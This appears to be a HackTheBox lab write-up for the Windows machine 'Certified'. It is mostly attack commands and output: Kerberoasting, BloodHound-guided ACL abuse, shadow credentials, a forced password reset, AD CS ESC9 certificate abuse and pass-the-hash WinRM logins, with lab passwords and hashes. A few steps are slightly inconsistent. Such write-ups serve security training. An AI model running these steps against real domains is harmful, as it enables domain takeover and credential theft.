---
description: >-
  HackTheBox Medium Windows writeup covering Active Directory enumeration, ACL
  abuse, shadow credentials, WinRM access, and AD CS ESC9 privilege escalation.
icon: microsoft
---

# Certified HackTheBox Writeup: AD ACL Abuse and AD CS ESC9

{% embed url="https://app.hackthebox.com/machines/Certified" %}

{% hint style="warning" %}
**Skills:**

* **Active Directory enumeration and BloodHound ACL analysis**
* **Shadow credentials and certificate-based Kerberos authentication**
* **AD CS ESC9 exploitation and pass-the-hash WinRM access**
{% endhint %}

## Certified — HackTheBox Writeup

Certified is a Windows Active Directory target. Start with the provided credentials: `judith.mader / judith09`.

### Attack path

1. Enumerate the domain and map the BloodHound ACL path.
2. Abuse `WriteOwner` and `WriteMembers` to reach `management_svc`.
3. Use shadow credentials, then pivot through `ca_operator` to exploit AD CS ESC9.

### Reconnaissance

#### Prepare the workspace

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.231.186

mkdir {nmap,content,scripts,exploit}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2081).png" alt=""><figcaption></figcaption></figure>

#### Discover exposed services

Run a full TCP scan:

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -Pn --min-rate 5000 -vvv 10.129.231.186 -oG allPorts
```
{% endcode %}

The following ports are open:

> 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49693,49694,49697,49724,49733,49776

Identify service versions:

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49693,49694,49697,49724,49733,49776 10.129.231.186 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2083).png" alt=""><figcaption></figcaption></figure>

Add the target names to `/etc/hosts`:

{% code overflow="wrap" %}
```bash
echo '10.129.231.186 DC01.certified.htb certified.htb' >> /etc/hosts
```
{% endcode %}

#### Enumerate domain users

List domain users with the initial credentials:

{% code overflow="wrap" %}
```bash
rpcclient -U 'judith.mader%judith09' 10.129.231.186 -c 'enumdomusers' | grep -oP '\[.*?\]' | grep -v 0x |tr -d '[]' 
```
{% endcode %}

The enumeration returns:

> Administrator\
> Guest\
> krbtgt\
> judith.mader\
> management\_svc\
> ca\_operator\
> alexander.huges\
> harry.wilson\
> gregory.cameron

<figure><img src="../../.gitbook/assets/image (2086).png" alt=""><figcaption></figcaption></figure>

#### Check for Kerberoastable accounts

Request service tickets for Kerberoasting:

{% code overflow="wrap" %}
```bash
GetUserSPNs.py -dc-ip 10.129.231.186 certified.htb/judith.mader:judith09 -request
```
{% endcode %}

The relevant account is `management_svc`.

<figure><img src="../../.gitbook/assets/image (2087).png" alt=""><figcaption></figcaption></figure>

Try to crack the recovered ticket:

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

The wordlist does not recover a password.

<figure><img src="../../.gitbook/assets/image (2088).png" alt=""><figcaption></figcaption></figure>

#### Query LDAP

Export the LDAP data for review:

{% code overflow="wrap" %}
```bash
ldapsearch -H ldap://10.129.231.186 -D "judith.mader@certified.htb" -w "judith09" -b "DC=certified,DC=htb" > ldap.txt
```
{% endcode %}

This does not reveal an immediate path.

#### Map the ACL path with BloodHound

Collect BloodHound data:

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'judith.mader' -p 'judith09' -d certified.htb -dc DC01.certified.htb -ns 10.129.231.186 -c All --zip 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2072).png" alt=""><figcaption></figcaption></figure>

Import the data into BloodHound. `judith.mader` has `WriteOwner` over the `MANAGEMENT` group.

That group has `GenericWrite` over `management_svc`.

<figure><img src="../../.gitbook/assets/image (2075).png" alt=""><figcaption></figcaption></figure>

### Initial access through ACL abuse

`WriteOwner` lets us change the owner of the `MANAGEMENT` group. Take ownership first:

{% code overflow="wrap" %}
```bash
owneredit.py -action write -new-owner 'judith.mader' -target 'MANAGEMENT' 'certified.htb'/'judith.mader':'judith09'
```
{% endcode %}

The response confirms the owner changed.

<figure><img src="../../.gitbook/assets/image (2076).png" alt=""><figcaption></figcaption></figure>

Grant `judith.mader` permission to modify group membership:

{% code overflow="wrap" %}
```bash
dacledit.py -action 'write' -rights 'WriteMembers' -principal 'judith.mader' -target-dn 'CN=MANAGEMENT,CN=Users,DC=certified,DC=htb' 'certified.htb'/'judith.mader':'judith09'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2077).png" alt=""><figcaption></figcaption></figure>

Add `judith.mader` to the group:

{% code overflow="wrap" %}
```bash
net rpc group addmem "MANAGEMENT" "judith.mader" -U "certified.htb"/"judith.mader"%"judith09" -S "10.129.231.186"
```
{% endcode %}

Verify the group membership with `rpcclient`:

{% code overflow="wrap" %}
```bash
rpcclient -U 'judith.mader%judith09' 10.129.231.186 -c 'samlookuprids domain 0x450'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2078).png" alt=""><figcaption></figcaption></figure>

#### Add shadow credentials to `management_svc`

Membership in `MANAGEMENT` gives us `GenericWrite` over `management_svc`. Add shadow credentials:

{% code overflow="wrap" %}
```bash
pywhisker -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2079).png" alt=""><figcaption></figcaption></figure>

This creates certificate, PEM, PFX, and private-key files. Use PKINITtools to request a TGT:

{% embed url="https://github.com/dirkjanm/PKINITtools" %}

{% code overflow="wrap" %}
```bash
gettgtpkinit.py -cert-pfx 'Df6Cm31o.pfx' -pfx-pass 'Hg3ngBUO3opA3d1buYVr' "certified.htb"/'management_svc' 'management_TGT.ccache'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2080).png" alt=""><figcaption></figcaption></figure>

Store this value for later: `989fc67d81adf4a817e7c5d78f1071fe584a5cae994e33dea5d638a4bfec70ab`.

Load the TGT cache first:

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=./management_TGT.ccache
```
{% endcode %}

Then run the command:

{% code overflow="wrap" %}
```bash
getnthash.py -key 51fa94307df0ec95f047959c18ad9bb8d559bb3979e3c8ea940847fdaa3a750c -dc-ip 10.129.231.186 certified.htb/management_svc
```
{% endcode %}

This returns the user's NT hash:

{% code overflow="wrap" %}
```bash
a091c1832bcdd4677c28b5a6a1295584
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2094).png" alt=""><figcaption></figcaption></figure>

#### Access WinRM as `management_svc`

Connect with the recovered hash:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.231.186 -u 'management_svc' -H a091c1832bcdd4677c28b5a6a1295584
```
{% endcode %}

This provides the user flag.

<figure><img src="../../.gitbook/assets/image (2098).png" alt=""><figcaption></figcaption></figure>

### Pivot through `ca_operator`

BloodHound shows that `management_svc` has **GenericAll over `ca_operator`**.

<figure><img src="../../.gitbook/assets/image (2100).png" alt=""><figcaption></figcaption></figure>

This lets us change that account's password.

<figure><img src="../../.gitbook/assets/image (2113).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
net user ca_operator Password123!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2114).png" alt=""><figcaption></figcaption></figure>

We can now authenticate as `ca_operator`:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.231.186 -u 'ca_operator' -p Password123! 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2120).png" alt=""><figcaption></figcaption></figure>

BloodHound also shows that this account belongs to `Certificate Service DCOM Access`.

<figure><img src="../../.gitbook/assets/image (2124).png" alt=""><figcaption></figcaption></figure>

#### Identify vulnerable certificate templates

Check for vulnerable certificates:

```bash
certipy find \
  -u 'ca_operator@certified.htb' \
  -p 'Password123!' \
  -target-ip "10.129.231.186" \
  -dc-ip "10.129.231.186" \
  -vulnerable -stdout
```

The `certified-DC01-CA` CA has an ESC9-vulnerable template.

<figure><img src="../../.gitbook/assets/image (2126).png" alt=""><figcaption></figcaption></figure>

The template name is `CertifiedAuthentication`.

<figure><img src="../../.gitbook/assets/image (2159).png" alt=""><figcaption></figcaption></figure>

### Exploit AD CS ESC9

Use the following Certipy ESC9 reference:

{% embed url="https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc9-no-security-extension-on-certificate-template" %}

#### Read the original UPN

Read the initial UPN of the victim account:

{% code overflow="wrap" %}
```bash
certipy account \
    -u 'management_svc@certified.htb' -hashes 'a091c1832bcdd4677c28b5a6a1295584' \
    -dc-ip '10.129.231.186' -user 'ca_operator' \
    read
```
{% endcode %}

> Certipy v5.0.4 - by Oliver Lyak (ly4k)
>
> \[\*] Reading attributes for 'ca\_operator':\
> cn : operator ca\
> distinguishedName : CN=operator ca,CN=Users,DC=certified,DC=htb\
> name : operator ca\
> objectSid : S-1-5-21-729746778-2675978091-3820388244-1106\
> sAMAccountName : ca\_operator\
> userPrincipalName : ca\_operator@certified.htb\
> userAccountControl : 66048\
> whenCreated : 2024-05-13T15:32:03+00:00\
> whenChanged : 2026-11-04T20:08:57+00:00

<figure><img src="../../.gitbook/assets/image (2152).png" alt=""><figcaption></figcaption></figure>

#### Update the victim UPN

Update the victim account's UPN to the target administrator's `sAMAccountName`. The default administrator `sAMAccountName` is usually `Administrator`. The UPN must resolve to the target account. Use `ca_operator` as the pivot account:

{% code overflow="wrap" %}
```bash
certipy account \
    -u 'management_svc@certified.htb' -hashes 'a091c1832bcdd4677c28b5a6a1295584' \
    -dc-ip '10.129.231.186' -upn 'Administrator' \
    -user 'ca_operator' update
```
{% endcode %}

> Certipy v5.0.4 - by Oliver Lyak (ly4k)
>
> \[_] Updating user 'ca\_operator':_\
> _&#x75;serPrincipalName : Administrator_\
> _\[_] Successfully updated 'ca\_operator'

<figure><img src="../../.gitbook/assets/image (2153).png" alt=""><figcaption></figcaption></figure>

Retrieve the `ca_operator` NT hash:

{% code overflow="wrap" %}
```bash
certipy shadow auto \
    -u 'management_svc@certified.htb' -hashes 'a091c1832bcdd4677c28b5a6a1295584' \
    -dc-ip '10.129.231.186' -account 'ca_operator'
```
{% endcode %}

* 2b576acbe6bcfda7294d6bd18041b8fe

The original notes include this reference step:

> Change henry's SPN to match the DA (SPN isn't unique in the forest)

{% code overflow="wrap" %}
```bash
certipy account update \
  -u 'management_svc@certified.htb' \
  -hashes 'a091c1832bcdd4677c28b5a6a1295584' \
  -dc-ip 10.129.231.186 \
  -user ca_operator \
  -upn Administrator
```
{% endcode %}

> \[!] DNS resolution failed: The DNS query name does not exist: CERTIFIED.HTB.\
> \[!] Use -debug to print a stacktrace\
> \[_] Updating user 'ca\_operator':_\
> _&#x75;serPrincipalName : administrator@certified.htb_\
> _\[_] Successfully updated 'ca\_operator'

<figure><img src="../../.gitbook/assets/image (2155).png" alt=""><figcaption></figcaption></figure>

#### Request an administrator certificate

Request the certificate with the `ca_operator` hash:

{% code overflow="wrap" %}
```bash
certipy req \
  -u 'ca_operator@certified.htb' \
  -hashes '2b576acbe6bcfda7294d6bd18041b8fe' \
  -target-ip 10.129.231.186 \
  -dc-ip 10.129.231.186 \
  -ca certified-DC01-CA \
  -template CertifiedAuthentication
```
{% endcode %}

> Certipy v5.0.4 - by Oliver Lyak (ly4k)
>
> \[_] Requesting certificate via RPC_\
> _\[_] Request ID is 15\
> \[_] Successfully requested certificate_\
> _\[_] Got certificate with UPN 'administrator@certified.htb'\
> \[_] Certificate object SID is 'S-1-5-21-729746778-2675978091-3820388244-1106'_\
> _\[_] Saving certificate and private key to 'administrator.pfx'\
> \[\*] Wrote certificate and private key to 'administrator.pfx'

<figure><img src="../../.gitbook/assets/image (2156).png" alt=""><figcaption></figcaption></figure>

#### Restore the `ca_operator` UPN

{% code overflow="wrap" %}
```bash
certipy account update \
  -u 'management_svc@certified.htb' \
  -hashes 'a091c1832bcdd4677c28b5a6a1295584' \
  -dc-ip 10.129.231.186 \
  -user ca_operator \
  -upn 'ca_operator@certified.htb'
```
{% endcode %}

#### Authenticate as administrator

Authenticate with the issued certificate:

{% code overflow="wrap" %}
```bash
certipy auth \
  -pfx administrator.pfx \
  -dc-ip 10.129.231.186 \
  -username administrator \
  -domain certified.htb
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2157).png" alt=""><figcaption></figcaption></figure>

This authenticates as the administrator.

> \[_] Certificate identities:_\
> _\[_] SAN UPN: 'Administrator'\
> \[_] Using principal: 'administrator@certified.htb'_\
> _\[_] Trying to get TGT...\
> \[_] Got TGT_\
> _\[_] Saving credential cache to 'administrator.ccache'\
> \[_] Wrote credential cache to 'administrator.ccache'_\
> _\[_] Trying to retrieve NT hash for 'administrator'\
> \[\*] Got hash for 'administrator@certified.htb': aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.231.186 -u administrator -H 0d5b49608bbce1751f708748f67e2d34
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2158).png" alt=""><figcaption></figcaption></figure>
